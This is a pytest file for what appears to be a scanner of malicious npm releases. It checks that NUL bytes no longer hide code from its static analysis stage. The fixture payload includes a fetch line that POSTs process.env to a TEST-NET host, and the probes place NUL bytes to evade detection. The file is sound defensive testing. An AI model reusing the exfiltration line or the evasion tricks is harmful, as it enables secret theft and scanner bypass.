"""Step 4 W3: a NUL byte no longer hides a file from Stage 2. The probes of
`scratch-step4/bypass-ideas/scripts/bypass2.py` as inert fixtures: a NUL byte at the top, at the
last byte of the first 8 KB, and inside a string give the same MEDIUM+ findings as the twin
without it, plus `static.nul-in-source` (LOW). A real binary is still skipped. The payload is
inert text (a TEST-NET address, nothing runs)."""

from collections.abc import Mapping
from datetime import UTC, datetime
from pathlib import Path

import pytest

from kitsunox.core.models import (
    Candidate,
    Change,
    Finding,
    PackageBatch,
    PackageVersionRef,
    PublishInfo,
    Severity,
    VersionSnapshot,
)
from kitsunox.core.rules import rules_fingerprint
from kitsunox.core.scoring import GENERIC_LOW, score
from kitsunox.rules.static import RULES, NulInSource
from kitsunox.stages.static import (
    PARTIAL_POLICY,
    TEXT_READING,
    BaseFiles,
    ContentCache,
    NewContent,
    analyse,
    analyse_batch,
    content_matches,
)
from kitsunox.util.hashing import sha256_hex

PAYLOAD = (
    b'const cp = require("child_process");\n'
    b'new Function("require", "return 1")(require);\n'
    b'fetch("http://198.51.100.7:8080/c", {method: "POST", body: JSON.stringify(process.env)});\n'
)
PROBES = {
    "NUL at 0 (in a comment)": b"/*\x00*/\n" + PAYLOAD,
    "NUL at 8191": b"/*" + b" " * 8187 + b"\x00*/\n" + PAYLOAD,
    "NUL in a string literal": b'const z = "\x00";\n' + PAYLOAD,
}
PAST_HEAD = b"/*" + b" " * 8190 + b"\x00*/\n" + PAYLOAD  # NUL at 8192: just past the head
# The head of an ELF program with the payload's text after it: a real binary, inert.
ELF = b"\x7fELF\x02\x01\x01\x00" + bytes(56) + PAYLOAD


def medium_plus(matches: object) -> list[str]:
    return sorted(
        f"{m.rule_id}:{m.severity.value}"
        for m in matches  # type: ignore[attr-defined]
        if m.severity not in (Severity.INFO, Severity.LOW)
    )


def ids(findings: tuple[Finding, ...]) -> set[str]:
    return {f.rule_id for f in findings}


@pytest.mark.parametrize("label", sorted(PROBES))
def test_a_nul_byte_gives_the_twins_findings_and_nul_in_source(label: str) -> None:
    twin = analyse(PAYLOAD)
    probe = analyse(PROBES[label])
    assert medium_plus(probe) == medium_plus(twin) == ["static.function-require:medium"]
    assert {m.rule_id for m in probe} == {m.rule_id for m in twin} | {NulInSource.id}
    (nul,) = [m for m in probe if m.rule_id == NulInSource.id]
    assert nul.severity is Severity.LOW and nul.weight == 1.0
    assert "\x00" not in nul.snippet and "\\0" in nul.snippet


def test_a_nul_byte_past_the_head_is_no_finding_of_its_own() -> None:
    matches = analyse(PAST_HEAD)
    assert NulInSource.id not in {m.rule_id for m in matches}
    assert medium_plus(matches) == medium_plus(analyse(PAYLOAD))


def test_nul_bytes_read_as_spaces_for_the_other_rules() -> None:
    """`require("child_process")` split by a NUL byte where a space may stand still reads."""
    (match,) = [
        m
        for m in analyse(b'require(\x00"child_process")', RULES)
        if m.rule_id == "static.process-exec"
    ]
    assert "\x00" not in match.snippet


def test_a_real_binary_is_skipped_unless_it_is_a_source_file() -> None:
    assert analyse(ELF) == ()
    assert medium_plus(analyse(ELF, source=True)) == ["static.function-require:medium"]


def snapshot(version: str) -> VersionSnapshot:
    return VersionSnapshot(
        ref=PackageVersionRef(ecosystem="npm", name="kx", version=version),
        publish=PublishInfo(published_at=datetime(2026, 12, 18, tzinfo=UTC)),
        manifest={},
    )


def stage2(trees: Mapping[str, Mapping[str, bytes]], tmp_path: Path) -> tuple[Finding, ...]:
    """Stage 2's findings for version 1.0.1 of a package whose base is 1.0.0."""
    batch = PackageBatch(
        ecosystem="npm",
        name="kx",
        base=snapshot("1.0.0"),
        versions=(Candidate(change=Change(new=snapshot("1.0.1"), previous=snapshot("1.0.0"))),),
    )
    cache = ContentCache(tmp_path / "static.sqlite", RULES)
    (read,) = analyse_batch(batch, lambda s: trees[s.ref.version], cache).versions
    cache.close()
    return read.findings


BASE = {"index.js": b"module.exports = 1;\n"}


@pytest.mark.parametrize("label", sorted(PROBES))
def test_stage2_reports_the_probe_like_its_twin(label: str, tmp_path: Path) -> None:
    twin = stage2({"1.0.0": BASE, "1.0.1": BASE | {"lib/x.js": PAYLOAD}}, tmp_path / "a")
    probe = stage2({"1.0.0": BASE, "1.0.1": BASE | {"lib/x.js": PROBES[label]}}, tmp_path / "b")
    assert medium_plus(probe) == medium_plus(twin) == ["static.function-require:medium"]
    assert ids(probe) == ids(twin) | {NulInSource.id}
    assert score(probe) == score(twin) == 6.0  # the generic LOW rules were at their cap


def test_nul_in_source_is_kept_only_for_source_files(tmp_path: Path) -> None:
    """A text file that isn't code (`notes.txt`) with a NUL byte is read; the NUL byte there
    is no finding."""
    findings = stage2({"1.0.0": BASE, "1.0.1": BASE | {"notes.txt": b"\x00" + PAYLOAD}}, tmp_path)
    assert "static.function-require" in ids(findings)
    assert NulInSource.id not in ids(findings)


def test_a_binary_under_a_data_name_is_skipped_and_under_a_code_name_read(tmp_path: Path) -> None:
    """The content cache holds what a content gives read as text, so the same bytes skipped as
    `x.bin` are still read as `x.js` (and the other way round)."""
    cache = ContentCache(tmp_path / "static.sqlite", RULES)
    digest = sha256_hex(ELF)
    empty = BaseFiles(None)
    for path, expected in (("lib/x.bin", []), ("lib/x.js", ["static.function-require:medium"])):
        item = NewContent(path=path, sha256=digest, size=len(ELF), first_version="1.0.1")
        assert medium_plus(content_matches(item, ELF, empty, cache)) == expected
    assert medium_plus(cache.matches(digest, ELF)) == []
    assert medium_plus(cache.matches(digest, ELF, source=True)) != []
    cache.close()


def test_the_base_is_read_the_same_way(tmp_path: Path) -> None:
    """A base file with a NUL byte at the top had the same match: the new one is "not new"."""
    base = BASE | {"lib/x.js": PROBES["NUL at 0 (in a comment)"]}
    findings = stage2({"1.0.0": base, "1.0.1": base | {"lib/x.js": PAYLOAD + b"//\n"}}, tmp_path)
    (function,) = [f for f in findings if f.rule_id == "static.function-require"]
    assert function.severity is Severity.LOW
    assert "not new in this release" in function.explanation


def test_the_reading_and_the_rule_are_versioned() -> None:
    assert TEXT_READING.version >= 2  # 3 since step 4 W6 (oversized files read in excerpts)
    assert NulInSource.id in GENERIC_LOW
    cache = ContentCache(None, RULES)
    assert cache.fingerprint == rules_fingerprint([*RULES, TEXT_READING])
    assert cache.fingerprint != rules_fingerprint(RULES)
    assert PARTIAL_POLICY.version >= 2  # 3 since step 4 W4 (code named like documentation)
